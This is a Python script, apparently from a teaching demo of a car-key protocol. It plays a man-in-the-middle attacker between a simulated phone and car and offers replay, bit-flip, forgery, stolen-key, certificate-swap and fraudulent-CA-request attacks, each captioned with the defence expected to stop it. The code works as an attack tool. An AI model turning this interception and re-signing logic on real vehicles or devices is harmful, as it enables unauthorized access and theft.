#!/usr/bin/env python3
"""Attacker side: MITM proxy + attack menu (replay, tamper, forgery, key swaps).

Run: demo/Launch_Car.py, then this, then demo/Launch_phone.py --port 6000.
Send one honest command from the phone first so a packet gets captured.
"""

import argparse
import hashlib
import json
import socket
import sys
import threading
from datetime import datetime, timedelta, timezone
from pathlib import Path

_REPO_ROOT = Path(__file__).resolve().parent.parent
if str(_REPO_ROOT) not in sys.path:
    sys.path.insert(0, str(_REPO_ROOT))

from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import rsa

from crypto.aes_gcm import (
    decrypt_message,
    encrypt_message,
    generate_session_key,
    pack_signed_command,
    unpack_signed_command,
)
from crypto.key_exchange import decrypt_session_key, encrypt_session_key
from crypto.signatures import load_private_key_pem, sign_payload, verify_payload
from helper.demo_protocol import (
    b64_decode,
    b64_encode,
    decode_packet,
    dumps_line,
    encode_packet,
    is_pairing_message,
    make_pairing_message,
    print_resolution,
    public_key_from_pem_text,
    public_key_pem_text,
)
from helper.demo_view import banner, menu, panel
from helper.events import emit
from helper.pki import (
    PolicyError,
    cert_pem_text,
    common_name,
    issue_certificate,
    load_cert_pem,
    make_csr,
    request_certificate,
)
from receiver.response import RESPONSE_AAD
from sender.command import create_command, serialize_command

VEHICLE_ID = "CAR_001"
KEYS = _REPO_ROOT / "keys"
FORGED_SEQUENCE = 999


def _stamp(when=None) -> str:
    moment = when or datetime.now(timezone.utc)
    return moment.strftime("%Y-%m-%dT%H:%M:%SZ")


def _fingerprint(public_key) -> str:
    der = public_key.public_bytes(
        serialization.Encoding.DER,
        format=serialization.PublicFormat.SubjectPublicKeyInfo,
    )
    return hashlib.sha256(der).hexdigest()[:32]


class Attacker:
    """MITM proxy plus attack launcher. Every crypto step calls the team API."""

    def __init__(self, car_host: str, car_port: int, listen_port: int):
        self.car_host = car_host
        self.car_port = car_port
        self.listen_port = listen_port
        self.car = None
        self.phone = None
        self.vehicle_public = None      # learned from the wire during pairing
        self.captured = None            # last request line seen on the wire
        self.pending = (None, None, None)
        self.injecting = False
        self.replied = threading.Event()
        self.last_result = None
        # In-transit key-substitution state (the missing-PKI attacks).
        # The public keys/certificates travel over the connection at pairing,
        # so the attacker swaps them while they fly -- no files are touched.
        self.attacker_private = None
        self.attacker_cert = None       # self-signed impostor certificate
        self.swap_vehicle = False       # swap what the PHONE receives
        self.car_greeting = None        # the car's original PAIRING message
        self.sub_relaying = False
        self.flight_session = None
        self.vehicle_key_event = threading.Event()
        self.reader_running = False

    # ------------------------------------------------------------ connections

    def connect_car(self) -> None:
        self._ensure_car()

    def start(self) -> None:
        # The car reader is spawned by _ensure_car() when a connection exists;
        # spawning it earlier would run recv() on no socket.
        threading.Thread(target=self._proxy_loop, daemon=True).start()

    def _proxy_loop(self) -> None:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as server:
            server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            server.bind(("0.0.0.0", self.listen_port))
            server.listen()
            emit("proxy_listening", port=self.listen_port)
            banner(
                "ATTACKER",
                f"Proxy listening on 0.0.0.0:{self.listen_port}. Waiting for the phone.",
            )
            while True:
                phone, address = server.accept()
                self.phone = phone
                banner(
                    "ATTACKER",
                    f"Phone {address[0]}:{address[1]} connected. It thinks this is the car.",
                )
                if not self._greet_phone(phone):
                    phone.close()
                    self.phone = None
                    continue
                try:
                    self._phone_pump(phone, address)
                finally:
                    phone.close()
                    self.phone = None
                    print(f"\nPhone {address[0]}:{address[1]} left. The capture stays available.")

    def _greet_phone(self, phone: socket.socket) -> bool:
        """Play the car during pairing: hand the phone the vehicle credentials."""
        if not self._ensure_car():
            return False
        if self.vehicle_public is None:
            print("Waiting for the car's public key ...")
            self.vehicle_key_event.wait(timeout=5)
        if self.vehicle_public is None:
            print("Never received the car's public key. Is the car running?")
            return False
        if self.swap_vehicle and self.attacker_private is not None:
            message = make_pairing_message(
                self.attacker_private.public_key(),
                "vehicle",
                cert_pem_text(self._impostor_cert()),
            )
            note = (
                "GREETING SWAPPED: presenting the attacker's SELF-SIGNED"
                "\ncertificate. With PKI on, the phone will reject this."
            )
        else:
            message = self.car_greeting
            note = "Pairing forwarded unchanged: the phone received the car's real credentials."
        phone.sendall(dumps_line(message))
        emit("attacker_greeted_phone", swapped=bool(self.swap_vehicle and self.attacker_private))
        banner("ATTACKER", note)
        return True

    def _impostor_cert(self):
        """A certificate the attacker signed THEMSELVES -- no CA behind it."""
        if self.attacker_cert is None:
            self.attacker_cert = issue_certificate(
                self._attacker_keypair(), None, self.attacker_private.public_key(),
                "Attacker Impostor Key",
            )
        return self.attacker_cert

    def attack_demand_cert(self) -> None:
        self._attacker_keypair()
        try:
            ca_key = load_private_key_pem(KEYS / "ca" / "ca_private.pem")
        except FileNotFoundError:
            print("No manufacturer CA on this machine (keys/ca/ca_private.pem missing).")
            emit("attack_unavailable", reason="No manufacturer CA (keys/ca/ca_private.pem missing).")
            return
        csr = make_csr(self.attacker_private, f"AutoKey Owner {VEHICLE_ID}")
        emit("attack_started", attack=6, title="Claim account-5102 for an owner certificate")
        panel(
            "ATTACK 6  ·  CLAIM account-5102 FOR AN OWNER CERTIFICATE",
            [
                ("text", "The attacker builds a valid owner CSR with their own device key"),
                ("text", "and claims account-5102. Proof-of-possession passes."),
                ("text", "They do NOT sign the request with the account owner's key."),
            ],
        )
        try:
            cert = request_certificate(
                ca_key,
                load_cert_pem(KEYS / "ca" / "ca_cert.pem"),
                csr,
                VEHICLE_ID,
                "account-5102",
                "owner",
                KEYS / "ca" / "registry.json",
            )
            emit("ca_issued", attack=6, cn=common_name(cert))
            panel(
                "ATTACK 6  ·  UNEXPECTED",
                [("text", f"The CA issued it ({common_name(cert)}) -- the issuance policy is broken.")],
            )
        except PolicyError as reason:
            emit("ca_refused", attack=6, reason=str(reason))
            panel(
                "ATTACK 6  ·  REFUSED BY THE CA",
                [
                    ("text", "The CA will not believe the account string alone:"),
                    ("text", str(reason)),
                    ("text", "No owner certificate for the attacker's device key."),
                ],
            )

    def attack_impersonate_vehicle(self) -> None:
        self._attacker_keypair()
        try:
            ca_key = load_private_key_pem(KEYS / "ca" / "ca_private.pem")
        except FileNotFoundError:
            print("No manufacturer CA on this machine (keys/ca/ca_private.pem missing).")
            emit("attack_unavailable", reason="No manufacturer CA (keys/ca/ca_private.pem missing).")
            return
        csr = make_csr(self.attacker_private, f"AutoKey Vehicle {VEHICLE_ID}")
        emit("attack_started", attack=7, title="Impersonate the car (re-issuance)")
        panel(
            "ATTACK 7  ·  IMPERSONATE THE CAR (RE-ISSUANCE)",
            [
                ("text", "The attacker asks the CA to certify their key as the vehicle."),
                ("text", "They use the correct account string and a valid vehicle CSR."),
                ("text", "The manufacturer already recorded the real vehicle key fingerprint."),
            ],
        )
        try:
            cert = request_certificate(
                ca_key,
                load_cert_pem(KEYS / "ca" / "ca_cert.pem"),
                csr,
                VEHICLE_ID,
                "account-5102",
                "vehicle",
                KEYS / "ca" / "registry.json",
            )
            emit("ca_issued", attack=7, cn=common_name(cert))
            panel(
                "ATTACK 7  ·  UNEXPECTED",
                [("text", f"The CA re-issued the vehicle ({common_name(cert)}) -- key continuity is broken.")],
            )
        except PolicyError as reason:
            emit("ca_refused", attack=7, reason=str(reason))
            panel(
                "ATTACK 7  ·  REFUSED BY THE CA",
                [
                    ("text", "Vehicle identity was bound by the manufacturer; a different key is rejected:"),
                    ("text", str(reason)),
                    ("text", "Squatting first on the network cannot happen -- the CA root issued before go-live."),
                ],
            )

    def _phone_pump(self, phone: socket.socket, address) -> None:
        buffer = b""
        while True:
            chunk = phone.recv(4096)
            if not chunk:
                return
            buffer += chunk
            while b"\n" in buffer:
                line, buffer = buffer.split(b"\n", 1)
                if not line.strip():
                    continue
                try:
                    incoming = json.loads(line.decode("utf-8"))
                except json.JSONDecodeError:
                    incoming = None
                if isinstance(incoming, dict) and is_pairing_message(incoming):
                    owner_key = public_key_from_pem_text(incoming["public_key_pem"])
                    emit("attacker_saw_owner_key", fingerprint=_fingerprint(owner_key),
                         has_certificate="certificate_pem" in incoming)
                    banner(
                        "ATTACKER",
                        "Captured the phone's owner credentials. Fingerprint "
                        + _fingerprint(owner_key),
                    )
                    self.car.sendall(dumps_line(incoming) + b"\n")
                    continue
                if self.swap_vehicle:
                    forwarded = self._mitm_request(line, address)
                    if forwarded is None:
                        continue
                    self.car.sendall(forwarded + b"\n")
                else:
                    self._capture(line, address)
                    self.car.sendall(line + b"\n")

    def _car_reader(self) -> None:
        self.reader_running = True
        try:
            buffer = b""
            while True:
                chunk = self.car.recv(4096)
                if not chunk:
                    return
                buffer += chunk
                while b"\n" in buffer:
                    line, buffer = buffer.split(b"\n", 1)
                    try:
                        incoming = json.loads(line.decode("utf-8"))
                    except json.JSONDecodeError:
                        incoming = None
                    if isinstance(incoming, dict) and is_pairing_message(incoming):
                        # The car's credentials, straight from the wire. The proxy
                        # greets phones itself, so this line is never forwarded.
                        self.vehicle_public = public_key_from_pem_text(
                            incoming["public_key_pem"]
                        )
                        self.car_greeting = incoming
                        self.vehicle_key_event.set()
                        emit("attacker_saw_car_key", fingerprint=_fingerprint(self.vehicle_public),
                             has_certificate="certificate_pem" in incoming)
                        banner(
                            "ATTACKER",
                            "Captured the car's credentials from pairing. Fingerprint "
                            + _fingerprint(self.vehicle_public)
                            + (" (certificate present)" if "certificate_pem" in incoming else " (no certificate)"),
                        )
                        continue
                    if isinstance(incoming, dict) and incoming.get("type") == "PAIRING_REJECTED":
                        emit("attacker_saw_pairing_rejected", reason=incoming.get("reason", ""))
                        banner(
                            "ATTACKER",
                            "THE CAR REJECTED THE PAIRING: "
                            + str(incoming.get("reason", ""))
                            + "\nThe PKI stopped the attack. No commands will flow.",
                        )
                        # fall through: the rejection still reaches the phone
                    if self.injecting:
                        self.injecting = False
                        self._show_reply(line)
                    elif self.sub_relaying and self.phone is not None:
                        self.sub_relaying = False
                        self.phone.sendall(self._mitm_response(line) + b"\n")
                    elif self.phone is not None:
                        self.phone.sendall(line + b"\n")
        finally:
            self.reader_running = False

    def _ensure_car(self) -> bool:
        """Reconnect to the car if the previous connection died (car was restarted)."""
        if self.car is None or not self.reader_running:
            try:
                if self.car is not None:
                    self.car.close()
            except OSError:
                pass
            try:
                self.car = socket.create_connection((self.car_host, self.car_port))
            except OSError as error:
                print(f"Cannot reach the car at {self.car_host}:{self.car_port}: {error}")
                return False
            peer = self.car.getpeername()
            banner("ATTACKER", f"Connected to the car at {peer[0]}:{peer[1]}")
            threading.Thread(target=self._car_reader, daemon=True).start()
        return True

    # ---------------------------------------------------------------- capture

    def _capture(self, line: bytes, address) -> None:
        self.captured = line
        packet = decode_packet(json.loads(line.decode("utf-8")))
        emit("packet_captured", packet=encode_packet(packet))
        car = self.car.getpeername()
        panel(
            "ATTACKER  ·  PACKET CAPTURED",
            [
                ("text", f"PHONE {address[0]}:{address[1]}  →  CAR {car[0]}:{car[1]}"),
                ("text", "The sniffer sees the whole packet. Every field is public."),
                ("kv", "encrypted_session_key",
                    f"{len(packet['encrypted_session_key'])} B   unreadable: needs the vehicle private key"),
                ("kv", "nonce", f"{len(packet['nonce'])} B"),
                ("kv", "ciphertext",
                    f"{len(packet['ciphertext'])} B   command + signature, encrypted"),
                ("kv", "tag", f"{len(packet['tag'])} B"),
                ("text", "A byte-for-byte copy is saved. The menu below attacks with it."),
            ],
        )

    # --------------------------------------------------------------- injection

    def _inject(self, line: bytes, packet, plaintext, signature) -> dict | None:
        self.pending = (packet, plaintext, signature)
        self.replied.clear()
        self.injecting = True
        self.car.sendall(line + b"\n")
        self.replied.wait(timeout=10)
        return self.last_result

    def _show_reply(self, line: bytes) -> None:
        self.last_result = json.loads(line.decode("utf-8"))
        result = self.last_result
        emit("attack_result", **{key: result.get(key) for key in (
            "accepted", "step_failed", "reason", "command", "sequence", "last_sequence")})
        packet, plaintext, signature = self.pending
        shown = {key: result[key] for key in result if key != "reply"}
        if "reply" in result:
            shown["reply"] = "(encrypted response present)"
        panel(
            "ATTACKER  ·  CAR'S REPLY  (intercepted, the phone never saw this)",
            [("text", json.dumps(shown, indent=2))],
        )
        print_resolution(packet, result, plaintext, signature)
        self.replied.set()

    # --------------------------------------------------- key substitution (PKI)

    def _attacker_keypair(self):
        if self.attacker_private is None:
            self.attacker_private = rsa.generate_private_key(public_exponent=65537, key_size=2048)
        return self.attacker_private

    def attack_arm_vehicle_swap(self) -> None:
        """Arm the in-transit swap of the credentials the PHONE receives."""
        self._attacker_keypair()
        self.swap_vehicle = True
        emit("swap_armed", attacker_fingerprint=_fingerprint(self.attacker_private.public_key()))
        panel(
            "ATTACK 5  ·  ARMED: IMPOSTOR CERTIFICATE IN TRANSIT",
            [
                ("text", "When the next phone pairs through this proxy, it receives the"),
                ("text", "attacker's SELF-SIGNED certificate instead of the car's --"),
                ("text", "swapped while it flew. No file was touched."),
                ("text", ""),
                ("text", "WHAT HAPPENS NEXT depends on the PKI:"),
                ("text", "  PKI on  -> the phone verifies against AutoKey Root CA, sees the"),
                ("text", "             certificate is NOT from the CA, and refuses to pair."),
                ("text", "  PKI off -> the phone trusts the bare key: transparent middleman."),
                ("text", ""),
                ("text", "NEXT: restart the phone and watch the pairing step."),
            ],
        )

    def attack_disarm(self) -> None:
        """Disarm the in-transit substitution; the next pairing is honest."""
        self.swap_vehicle = False
        emit("swap_disarmed")
        panel(
            "DISARMED",
            [
                ("text", "The substitution is off. The next pairing through the proxy"),
                ("text", "exchanges the real certificates again."),
            ],
        )

    def _mitm_request(self, line: bytes, address) -> bytes | None:
        """Read the phone's packet with the attacker key, re-wrap for the real car."""
        packet = decode_packet(json.loads(line.decode("utf-8")))
        try:
            session = decrypt_session_key(packet["encrypted_session_key"], self.attacker_private)
        except Exception:
            emit("mitm_unwrap_failed")
            print("Unwrap failed: this phone holds the real key (it paired before the swap).")
            print("Forwarding unchanged. Restart the phone to pair through the swap.")
            return line
        self.flight_session = session
        inner = decrypt_message(packet["nonce"], packet["ciphertext"], packet["tag"], session)
        payload, signature = unpack_signed_command(inner)
        command = json.loads(payload.decode("utf-8"))
        packet["encrypted_session_key"] = encrypt_session_key(session, self.vehicle_public)
        self.sub_relaying = True
        emit("takeover", command=command, session_key=session.hex(),
             rewrapped=encode_packet(packet))
        panel(
            "ATTACK 5  ·  THE ATTACKER READS THE COMMAND",
            [
                ("text", "The phone encrypted the session key to the ATTACKER'S key."),
                ("text", "The attacker opens it with their own private key:"),
                ("text", json.dumps(command, sort_keys=True, indent=2)),
                ("hex", "Session key recovered", session),
                ("text", "Then the packet is re-wrapped with the REAL vehicle public key"),
                ("text", "and forwarded. The car sees a normal command, the owner sees"),
                ("text", "SUCCESS -- nobody notices the middleman. Compare the key"),
                ("text", "fingerprints on the phone and car start-up panels: they disagree."),
            ],
        )
        return dumps_line(encode_packet(packet))

    def _mitm_response(self, line: bytes) -> bytes:
        """Re-sign the car's reply with the attacker's key so the phone accepts it."""
        result = json.loads(line.decode("utf-8"))
        reply = result.get("reply")
        if not reply:
            return line   # rejection: nothing to re-sign, forward as is
        try:
            plaintext = decrypt_message(
                b64_decode(reply["nonce"]),
                b64_decode(reply["ciphertext"]),
                b64_decode(reply["tag"]),
                self.flight_session,
                RESPONSE_AAD,
            )
            payload, signature = unpack_signed_command(plaintext)
            verify_payload(payload, signature, self.vehicle_public)
            forged = sign_payload(payload, self.attacker_private)
            nonce, ciphertext, tag = encrypt_message(
                pack_signed_command(payload, forged), self.flight_session, RESPONSE_AAD
            )
        except Exception as error:
            panel("ATTACK 5  ·  RELAY NOTE", [("text", f"Forwarding unchanged: {error}")])
            return line
        result["reply"] = {
            "nonce": b64_encode(nonce),
            "ciphertext": b64_encode(ciphertext),
            "tag": b64_encode(tag),
        }
        emit("takeover_reply", response=json.loads(payload.decode("utf-8")),
             attacker_fingerprint=_fingerprint(self.attacker_private.public_key()))
        panel(
            "ATTACK 5  ·  REPLY RE-SIGNED",
            [
                ("text", "The car's genuine reply was verified with the real vehicle key,"),
                ("text", "then re-signed with the ATTACKER'S key and re-encrypted."),
                ("text", "The phone verifies it against the attacker's key -- which the"),
                ("text", "phone now believes is the vehicle. SUCCESS looks completely normal."),
            ],
        )
        return dumps_line(result)

    # ----------------------------------------------------------------- attacks

    def attack_replay(self) -> None:
        if self.captured is None:
            print("Nothing captured yet. Run the phone through the proxy first.")
            emit("attack_unavailable", reason="Nothing captured yet: send one command from the phone first.")
            return
        packet = decode_packet(json.loads(self.captured.decode("utf-8")))
        emit("attack_started", attack=1, title="Replay captured packet", packet=encode_packet(packet))
        panel(
            "ATTACK 1  ·  REPLAY",
            [
                ("text", "Re-sending the captured packet byte for byte."),
                ("text", "Nothing is modified, so unwrap, decryption and the owner"),
                ("text", "signature will ALL pass. The only defense left is the car's"),
                ("text", "memory: the rolling sequence counter."),
            ],
        )
        return self._inject(self.captured, packet, None, None)

    def attack_tamper(self) -> None:
        if self.captured is None:
            print("Nothing captured yet. Run the phone through the proxy first.")
            emit("attack_unavailable", reason="Nothing captured yet: send one command from the phone first.")
            return
        packet = decode_packet(json.loads(self.captured.decode("utf-8")))
        flipped = bytearray(packet["ciphertext"])
        flipped[0] ^= 0x01
        packet["ciphertext"] = bytes(flipped)
        emit("attack_started", attack=2, title="Flip one ciphertext bit", packet=encode_packet(packet))
        panel(
            "ATTACK 2  ·  MODIFY ONE BIT",
            [
                ("text", "One byte inside the captured ciphertext was changed."),
                ("text", "The attacker is editing bytes they cannot read."),
                ("text", "The AES-GCM tag covers the ciphertext, so decryption stops."),
            ],
        )
        return self._inject(dumps_line(encode_packet(packet)), packet, None, None)

    def _forged_packet(self, plaintext: bytes, signature: bytes) -> dict:
        if self.vehicle_public is None:
            raise RuntimeError("No car public key captured yet. Connect to the car first.")
        session = generate_session_key()
        nonce, ciphertext, tag = encrypt_message(pack_signed_command(plaintext, signature), session)
        return {
            "encrypted_session_key": encrypt_session_key(session, self.vehicle_public),
            "nonce": nonce,
            "ciphertext": ciphertext,
            "tag": tag,
        }

    def attack_forge_own_key(self) -> None:
        command = create_command(VEHICLE_ID, "UNLOCK", FORGED_SEQUENCE, _stamp())
        payload = serialize_command(command)
        attacker_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
        signature = sign_payload(payload, attacker_key)
        packet = self._forged_packet(payload, signature)
        emit("attack_started", attack=3, title="Forge with own key", packet=encode_packet(packet),
             plaintext=payload.decode())
        panel(
            "ATTACK 3  ·  FORGERY WITH THE ATTACKER'S OWN KEY",
            [
                ("text", "The attacker generated their own RSA key pair and signed the fake"),
                ("text", f"command {command['command']} #{FORGED_SEQUENCE} with it."),
                ("text", "The command was encrypted with the attacker's own AES key, and"),
                ("text", "that key was wrapped with the VEHICLE PUBLIC key -- which is public."),
                ("text", "So unwrap and decryption will SUCCEED. Only the owner signature"),
                ("text", "check can unmask this command."),
            ],
        )
        return self._inject(dumps_line(encode_packet(packet)), packet, payload, signature)

    def attack_forge_stolen(self) -> None:
        key_path = KEYS / "owner" / "owner_private.pem"
        if not key_path.exists():
            print("No owner_private.pem on this machine. That file would be the loot.")
            emit("attack_unavailable", reason="keys/owner/owner_private.pem is missing: start the phone once to create it.")
            return
        owner_private = load_private_key_pem(key_path)
        old = datetime.now(timezone.utc) - timedelta(minutes=2)
        command = create_command(VEHICLE_ID, "UNLOCK", FORGED_SEQUENCE, _stamp(old))
        payload = serialize_command(command)
        signature = sign_payload(payload, owner_private)
        packet = self._forged_packet(payload, signature)
        emit("attack_started", attack=4, title="Stolen owner key, expired time",
             packet=encode_packet(packet), plaintext=payload.decode())
        panel(
            "ATTACK 4  ·  STOLEN OWNER KEY, EXPIRED COMMAND",
            [
                ("text", "This simulates the owner's private key falling into the attacker's hands."),
                ("text", f"The fake {command['command']} #{FORGED_SEQUENCE} carries a GENUINE signature,"),
                ("text", "so the owner check will pass."),
                ("text", "But its timestamp is two minutes old, outside the 30-second window."),
                ("text", "The replay window is the last defense that still works."),
            ],
        )
        return self._inject(dumps_line(encode_packet(packet)), packet, payload, signature)


def _menu(attacker: Attacker) -> None:
    captured = "1 packet captured" if attacker.captured else "nothing captured yet"
    swaps = []
    if attacker.swap_vehicle:
        swaps.append("vehicle:impostor-cert")
    state = " · ".join(swaps) if swaps else "no swaps armed"
    menu(
        [
            f"Proxy :{attacker.listen_port}  →  car {attacker.car_host}:{attacker.car_port}     {captured}",
            f"{state}",
            "",
            "[1] Replay captured packet        [2] Flip one bit in it",
            "[3] Forge with own key            [4] Forge with STOLEN owner key",
            "[5] Arm impostor-cert swap (MITM) [d] Disarm certificate swap",
            "[6] Claim account-5102 (owner)    [7] Impersonate the car (re-issuance)",
            "[q] Quit",
        ]
    )


def main() -> None:
    parser = argparse.ArgumentParser(description="AutoKey attacker demo")
    parser.add_argument("--car-host", default="127.0.0.1")
    parser.add_argument("--car-port", type=int, default=5000)
    parser.add_argument("--listen-port", type=int, default=6000)
    args = parser.parse_args()
    if not (KEYS / "owner" / "owner_private.pem").exists():
        print("Note: keys/owner/owner_private.pem not found -- attack 4 (stolen key) will be")
        print("unavailable. Generate keys with python demo/generate_ca.py if you want it.")

    banner("ATTACKER", "Man in the middle:   PHONE  →  ATTACKER  →  CAR")
    attacker = Attacker(args.car_host, args.car_port, args.listen_port)
    attacker.connect_car()
    attacker.start()
    actions = {
        "1": attacker.attack_replay,
        "2": attacker.attack_tamper,
        "3": attacker.attack_forge_own_key,
        "4": attacker.attack_forge_stolen,
        "5": attacker.attack_arm_vehicle_swap,
        "6": attacker.attack_demand_cert,
        "7": attacker.attack_impersonate_vehicle,
        "d": attacker.attack_disarm,
    }
    try:
        while True:
            _menu(attacker)
            choice = input("> ").strip().lower()
            if choice in actions:
                actions[choice]()
            elif choice in {"q", "quit", "exit"}:
                break
            else:
                print("Choose 1-7, d to disarm, or q.")
    except (EOFError, KeyboardInterrupt):
        print()
    finally:
        if attacker.car is not None:
            attacker.car.close()


if __name__ == "__main__":
    main()
